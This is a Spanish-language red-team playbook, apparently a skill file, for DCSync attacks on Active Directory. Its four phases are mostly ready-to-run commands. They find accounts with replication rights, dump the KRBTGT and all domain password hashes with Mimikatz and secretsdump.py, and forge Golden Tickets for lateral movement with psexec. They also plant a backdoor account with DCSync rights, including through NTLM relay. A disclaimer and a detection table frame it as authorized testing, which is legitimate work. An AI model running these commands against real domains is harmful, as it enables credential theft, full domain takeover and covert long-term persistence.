---`r`n---
name: conducting-domain-persistence-with-dcsync
description: Realizar ataques DCSync abusando de los derechos de replicación MS-DRSR (DS-Replication-Get-Changes/-All) para impersonar un Controlador de Dominio y extraer hashes de KRBTGT, Domain Admin y cuentas de servicio para la creación de Golden Tickets, típicamente con Mimikatz. Utilizar en engaños autorizados tras identificar principios con derechos de replicación, para establecer persistencia a largo plazo en el dominio o validar detecciones por abuso de replicación.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- active-directory
- dcsync
- persistence
- credential-dumping
- golden-ticket
- mimikatz
d3fend_techniques:
- Application Protocol Command Analysis
- Network Isolation
- Network Traffic Analysis
- Client-server Payload Profiling
- Platform Monitoring
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1003.006
- T1207
- T1098
---`r`n# Realizar Persistencia en Dominio con DCSync


> **Aviso Legal:** Esta habilidad es para pruebas de seguridad autorizadas y fines educativos únicamente. Su uso no autorizado contra sistemas que no posees o sobre los cuales no tienes permiso escrito para probar es ilegal y puede violar leyes de fraude informático.

## Introducción

DCSync es una técnica de ataque que abusa del Protocolo Remoto de Replicación del Servicio de Directorio Microsoft (MS-DRSR) para impersonar un Controlador de Dominio y solicitar datos de contraseña desde el DC objetivo. El ataque fue introducido por Benjamin Delpy (autor de Mimikatz) y Vincent Le Toux, aprovechando los derechos extendidos DS-Replication-Get-Changes y DS-Replication-Get-Changes-All. Cualquier principal (usuario o computadora) con estos derechos puede replicar hashes de contraseña para cualquier cuenta en el dominio, incluyendo la cuenta KRBTGT. Con el hash de KRBTGT, los atacantes pueden crear Golden Tickets para obtener persistencia indefinida en el dominio. DCSync se clasifica como MITRE ATT&CK T1003.006 y es una técnica crítica post-exploitación utilizada por grupos APT, incluyendo APT28 (Fancy Bear), APT29 (Cozy Bear) y FIN6.


## Cuándo Usar

- Cuando se realizan evaluaciones de seguridad que implican persistencia en dominio con DCSync
- Cuando se siguen procedimientos de respuesta a incidentes relacionados con eventos de seguridad
- Cuando se realizan pruebas de seguridad programadas o auditorías
- Cuando se validan controles de seguridad mediante pruebas prácticas

## Requisitos Previos

- Familiaridad con conceptos y herramientas de red teaming
- Acceso a un entorno de prueba o laboratorio para ejecución segura
- Python 3.8+ con dependencias requeridas instaladas
- Autorización adecuada para cualquier actividad de prueba

## Objetivos

- Identificar cuentas con derechos DCSync (replicación) en Active Directory
- Realizar DCSync usando Mimikatz o Impacket's secretsdump.py
- Extraer el hash de la cuenta KRBTGT para crear Golden Tickets
- Vaciar todos los hashes de contraseñas de usuarios del dominio para análisis de credenciales
- Crear Golden Tickets para acceso persistente al dominio
- Conceder derechos DCSync a una cuenta controlada como mecanismo alternativo de persistencia
- Documentar la cadena de ataque y mecanismos de persistencia

## Mapeo MITRE ATT&CK

- **T1003.006** - Extracción de credenciales del sistema operativo: DCSync
- **T1558.001** - Robo o creación de boletas Kerberos: Golden Ticket
- **T1222.001** - Modificación de permisos de archivos y directorios: Windows
- **T1098** - Manipulación de cuentas
- **T1078.002** - Cuentas válidas: Cuentas del dominio

## Flujo de Trabajo

### Fase 1: Identificar Cuentas con Derechos DCSync

1. Enumerar principios con derechos de replicación:
   ```powershell
   # Using PowerView
   Get-DomainObjectAcl -SearchBase "DC=domain,DC=local" -ResolveGUIDs |
     Where-Object { ($_.ObjectAceType -match 'Replicating') -and
                    ($_.ActiveDirectoryRights -match 'ExtendedRight') } |
     Select-Object SecurityIdentifier, ObjectAceType

   # Using BloodHound Cypher query
   MATCH (u)-[:DCSync|GetChanges|GetChangesAll*1..]->(d:Domain)
   RETURN u.name, d.name
   ```
2. Usando Impacket's FindDelegation o consulta LDAP personalizada:
   ```bash
   # Check with Impacket
   findDelegation.py domain.local/user:'Password123' -dc-ip 10.10.10.1
   ```
3. Cuentas predeterminadas con derechos DCSync:
   - Administradores del Dominio
   - Administradores Enterprise
   - Grupo de Controladores de Dominio
   - SYSTEM en los Controladores de Dominio

### Fase 2: Extracción de Credenciales mediante DCSync

1. Usando Mimikatz (Windows):
   ```powershell
   # Dump specific account (KRBTGT for Golden Ticket)
   mimikatz.exe "lsadump::dcsync /domain:domain.local /user:krbtgt"

   # Dump Domain Admin
   mimikatz.exe "lsadump::dcsync /domain:domain.local /user:administrator"

   # Dump all domain accounts
   mimikatz.exe "lsadump::dcsync /domain:domain.local /all /csv"
   ```
2. Usando Impacket secretsdump.py (Linux):
   ```bash
   # Dump all credentials
   secretsdump.py domain.local/admin:'Password123'@10.10.10.1

   # Dump specific user
   secretsdump.py -just-dc-user krbtgt domain.local/admin:'Password123'@10.10.10.1

   # Dump only NTLM hashes (no Kerberos keys)
   secretsdump.py -just-dc-ntlm domain.local/admin:'Password123'@10.10.10.1

   # Using Kerberos authentication
   export KRB5CCNAME=admin.ccache
   secretsdump.py -k -no-pass domain.local/admin@DC01.domain.local
   ```

### Fase 3: Creación del Golden Ticket

1. Usando Mimikatz con el hash extraído de KRBTGT:
   ```powershell
   # Create Golden Ticket
   mimikatz.exe "kerberos::golden /user:administrator /domain:domain.local \
     /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX \
     /krbtgt:<krbtgt_ntlm_hash> /ptt"

   # Create with specific group memberships
   mimikatz.exe "kerberos::golden /user:fakeadmin /domain:domain.local \
     /sid:S-1-5-21-XXXXXXXXXX \
     /krbtgt:<krbtgt_ntlm_hash> \
     /groups:512,513,518,519,520 /ptt"
   ```
2. Usando Impacket ticketer.py (Linux):
   ```bash
   # Create Golden Ticket
   ticketer.py -nthash <krbtgt_ntlm_hash> -domain-sid S-1-5-21-XXXXXXXXXX \
     -domain domain.local administrator

   # Use the ticket
   export KRB5CCNAME=administrator.ccache
   psexec.py -k -no-pass domain.local/administrator@DC01.domain.local
   ```

### Fase 4: Persistencia mediante Derechos DCSync

1. Conceder derechos DCSync a una cuenta controlada para persistencia:
   ```powershell
   # Using PowerView - Add DS-Replication-Get-Changes-All rights
   Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=local" \
     -PrincipalIdentity backdoor_user -Rights DCSync

   # Verify rights were added
   Get-DomainObjectAcl -SearchBase "DC=domain,DC=local" -ResolveGUIDs |
     Where-Object { $_.SecurityIdentifier -match "backdoor_user_SID" }
   ```
2. Usando ntlmrelayx.py para escalación automática de derechos DCSync mediante relay:
   ```bash
   # Relay authentication to add DCSync rights
   ntlmrelayx.py -t ldap://DC01.domain.local --escalate-user backdoor_user
   ```

## Herramientas y Recursos

| Herramienta | Propósito | Plataforma |
|-------------|-----------|------------|
| Mimikatz    | Extracción DCSync, creación de Golden Ticket | Windows |
| secretsdump.py | DCSync remoto (Impacket) | Linux (Python) |
| ticketer.py | Creación de Golden Ticket (Impacket) | Linux (Python) |
| PowerView   | Enumeración y modificación de ACLs | Windows (PowerShell) |
| Rubeus      | Manipulación de boletas Kerberos | Windows (.NET) |
| ntlmrelayx.py | Escalación de derechos DCSync mediante relay | Linux (Python) |

## Hashes Críticos a Extraer

| Cuenta       | Propósito             | Valor de Persistencia     |
|--------------|-----------------------|----------------------------|
| krbtgt       | Creación de Golden Ticket | Acceso indefinido al dominio |
| Administrator | Acceso directo DA      | Acceso privilegiado inmediato |
| Cuentas de servicio | Movimiento lateral   | Acceso a servicios en el dominio |
| Cuentas de computadora | Creación de Silver Ticket | Impersonación a nivel de servicio |

## Firmas de Detección

| Indicador                     | Método de Detección                 |
|------------------------------|-------------------------------------|
| Llamadas RPC DrsGetNCChanges desde fuentes no DC | Monitoreo de tráfico DRSUAPI desde IPs inusuales |
| Evento 4662 con GUIDs de Replicación de Directorio | Registro de Seguridad de Windows en el DC (GUIDs 1131f6aa-/1131f6ad-) |
| Evento 4624 con anomalías de Golden Ticket | Eventos de inicio de sesión con SIDs imposibles o usuarios inexistentes |
| Modificaciones de ACLs en objeto raíz del dominio | Evento 5136 (cambios en servicio de directorio) |
| Pico en el volumen de tráfico de replicación | Monitoreo de desviaciones respecto a la base de red |

## Criterios de Validación

- [ ] Enumeradas cuentas con derechos DCSync
- [ ] Extraído hash de KRBTGT mediante DCSync
- [ ] Vaciado exitoso de todas las credenciales del dominio
- [ ] Golden Ticket creado y validado para acceso DA
- [ ] Mecanismo de persistencia mediante derechos DCSync establecido (si está en alcance)
- [ ] Acceso al Controlador de Dominio validado con Golden Ticket
- [ ] Evidencias documentadas con valores hash y timestamps
- [ ] Recomendaciones de remediación proporcionadas (reinicio doble de KRBTGT, auditoría de ACL)